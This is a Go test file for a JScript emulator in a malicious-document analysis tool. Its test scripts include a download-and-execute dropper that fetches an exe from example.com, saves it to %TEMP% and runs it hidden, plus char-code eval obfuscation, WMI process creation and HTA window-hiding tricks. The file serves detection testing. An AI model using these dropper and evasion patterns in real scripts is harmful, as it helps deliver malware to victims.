package jscript_test

import (
	"strings"
	"testing"

	"github.com/debugactiveprocess/MaldocTrace/emulation"
	"github.com/debugactiveprocess/MaldocTrace/jscript"
	"github.com/debugactiveprocess/MaldocTrace/vba/runtime"
)

// runHost runs a script on an emulation host and returns its events as
// "type: resolved" lines.
func runHost(t *testing.T, src string) ([]string, *jscript.Interp) {
	events, rt, _ := runHostNotes(t, src)
	return events, rt
}

func runHostNotes(t *testing.T, src string) ([]string, *jscript.Interp, []string) {
	t.Helper()
	host := emulation.NewHost(nil)
	rt := jscript.New(host, runtime.Limits{MaxSteps: 2000000})
	rt.Run(jscript.Parse(src))
	var out []string
	for _, e := range host.Events() {
		out = append(out, e.Type+": "+strings.Join(e.Resolved, " | "))
	}
	return out, rt, append(host.Notes(), rt.Notes()...)
}

func wantEvent(t *testing.T, events []string, want string) {
	t.Helper()
	for _, e := range events {
		if strings.Contains(e, want) {
			return
		}
	}
	t.Errorf("no event containing %q in:\n%s", want, strings.Join(events, "\n"))
}

func TestDownloadAndRun(t *testing.T) {
	events, rt := runHost(t, `
var url = "http://" + ["example", "com"].join(".") + "/a.exe";
var x = new ActiveXObject("MSXML2.XMLHTTP");
x.open("GET", url, false);
x.send();
if (x.status == 200) {
  var s = new ActiveXObject("ADODB.Stream");
  s.Open();
  s.Type = 1;
  s.Write(x.responseBody);
  s.Position = 0;
  var sh = new ActiveXObject("WScript.Shell");
  var path = sh.ExpandEnvironmentStrings("%TEMP%") + "\\a.exe";
  s.SaveToFile(path, 2);
  s.Close();
  sh.Run(path, 0, false);
}`)
	wantEvent(t, events, "create_object: MSXML2.XMLHTTP")
	wantEvent(t, events, "http_open: GET http://example.com/a.exe")
	wantEvent(t, events, `wscript_shell_run: %TEMP%\a.exe`)
	wantEvent(t, events, `%TEMP%\a.exe`)
	if len(rt.Notes()) != 0 {
		t.Errorf("notes: %v", rt.Notes())
	}
}

func TestCOMMembers(t *testing.T) {
	// COM members are case-insensitive; a collection is callable and has
	// Item; a call can be assigned to.
	events, rt := runHost(t, `
var sh = WScript.CreateObject("wscript.shell");
sh.RUN("cmd /c echo one");
sh["run"]("cmd /c echo two");
var env = sh.Environment("PROCESS");
env("stage") = "cmd /c echo three";
sh.Run(env("STAGE"));
sh.Environment("USER").Item("x") = "v";
var d = new ActiveXObject("Scripting.Dictionary");
d.Add("k", "cmd /c echo four");
d.Item("j") = "cmd /c echo five";
sh.Run(d("k")); sh.Run(d.Item("j"));
var fso = new ActiveXObject("Scripting.FileSystemObject");
var f = fso.CreateTextFile("C:\\Users\\Public\\x.txt", true);
f.WriteLine("hello"); f.Close();
WScript.Echo(typeof sh, typeof sh.Run, WScript.ScriptName);
WScript.Sleep(1000);
`)
	for _, w := range []string{"echo one", "echo two", "echo three", "echo four", "echo five", `x.txt`} {
		wantEvent(t, events, w)
	}
	if len(rt.Notes()) != 0 {
		t.Errorf("notes: %v", rt.Notes())
	}
}

func TestEnumeratorAndWMI(t *testing.T) {
	events, _ := runHost(t, `
var wmi = GetObject("winmgmts:\\\\.\\root\\cimv2");
var items = wmi.ExecQuery("Select * from Win32_OperatingSystem");
var n = 0;
for (var e = new Enumerator(items); !e.atEnd(); e.moveNext()) { var os = e.item(); n++; }
var p = GetObject("winmgmts:\\\\.\\root\\cimv2:Win32_Process");
p.Create("cmd /c echo wmi" + n);
`)
	wantEvent(t, events, "get_object: winmgmts:")
	wantEvent(t, events, "wmi_process_create: cmd /c echo wmi")
}

func TestEvalAndFunctionRecorded(t *testing.T) {
	events, rt := runHost(t, `
var code = "";
var data = [110, 101, 119, 32, 65, 99, 116, 105, 118, 101, 88, 79, 98, 106, 101, 99, 116, 40, 34, 87, 83, 99, 114, 105, 112, 116, 46, 83, 104, 101, 108, 108, 34, 41, 46, 82, 117, 110, 40, 34, 99, 97, 108, 99, 34, 41];
for (var i = 0; i < data.length; i++) code += String.fromCharCode(data[i]);
eval(code);
new Function("x", "return new ActiveXObject('WScript.Shell').Run('notepad ' + x)")("a.txt");
eval("1");
`)
	wantEvent(t, events, `script_eval: new ActiveXObject("WScript.Shell").Run("calc")`)
	wantEvent(t, events, "wscript_shell_run: calc")
	wantEvent(t, events, "wscript_shell_run: notepad a.txt")
	if n := len(rt.Evals()); n != 2 {
		t.Errorf("evals = %d, want 2: %+v", n, rt.Evals())
	}
}

func TestUnknownValuesDoNotAbort(t *testing.T) {
	events, _, notes := runHostNotes(t, `
var sh = new ActiveXObject("WScript.Shell");
var o = new ActiveXObject("Some.Unknown.Object");
var v = o.Mystery(1);
if (v == "expected") sh.Run("cmd /c echo guarded");
sh.Run("cmd /c echo after");
`)
	wantEvent(t, events, "echo after")
	if len(notes) == 0 {
		t.Error("expected a note about the unknown object")
	}
}

func TestHTAStubs(t *testing.T) {
	host := emulation.NewHost(nil)
	rt := jscript.New(host, runtime.Limits{MaxSteps: 1000000})
	rt.EnableDOM()
	rt.Run(jscript.Parse(`
window.resizeTo(0, 0); window.moveTo(-100, -100);
document.write("<script>new ActiveXObject('WScript.Shell').Run('cmd /c echo written')</" + "script>");
setTimeout(function () { new ActiveXObject("WScript.Shell").Run("cmd /c echo timer"); window.close(); }, 500);
`))
	var all []string
	for _, e := range host.Events() {
		all = append(all, e.Type+": "+strings.Join(e.Resolved, " | "))
	}
	wantEvent(t, all, "echo written")
	wantEvent(t, all, "echo timer")
	if !strings.Contains(rt.DocumentHTML(), "<script>") {
		t.Errorf("document.write output not kept: %q", rt.DocumentHTML())
	}
}

func TestQuitIsExplored(t *testing.T) {
	events, rt := runHost(t, `
var sh = WScript.CreateObject("WScript.Shell");
if (WScript.Arguments.length == 0) WScript.Quit(1);
sh.Run("cmd /c echo after-quit");
while (true) { WScript.Quit(); }
`)
	wantEvent(t, events, "create_object: WScript.Shell")
	wantEvent(t, events, "echo after-quit")
	if !rt.Halted() || len(rt.Notes()) != 0 {
		t.Errorf("halted %v notes %v", rt.Halted(), rt.Notes())
	}
}
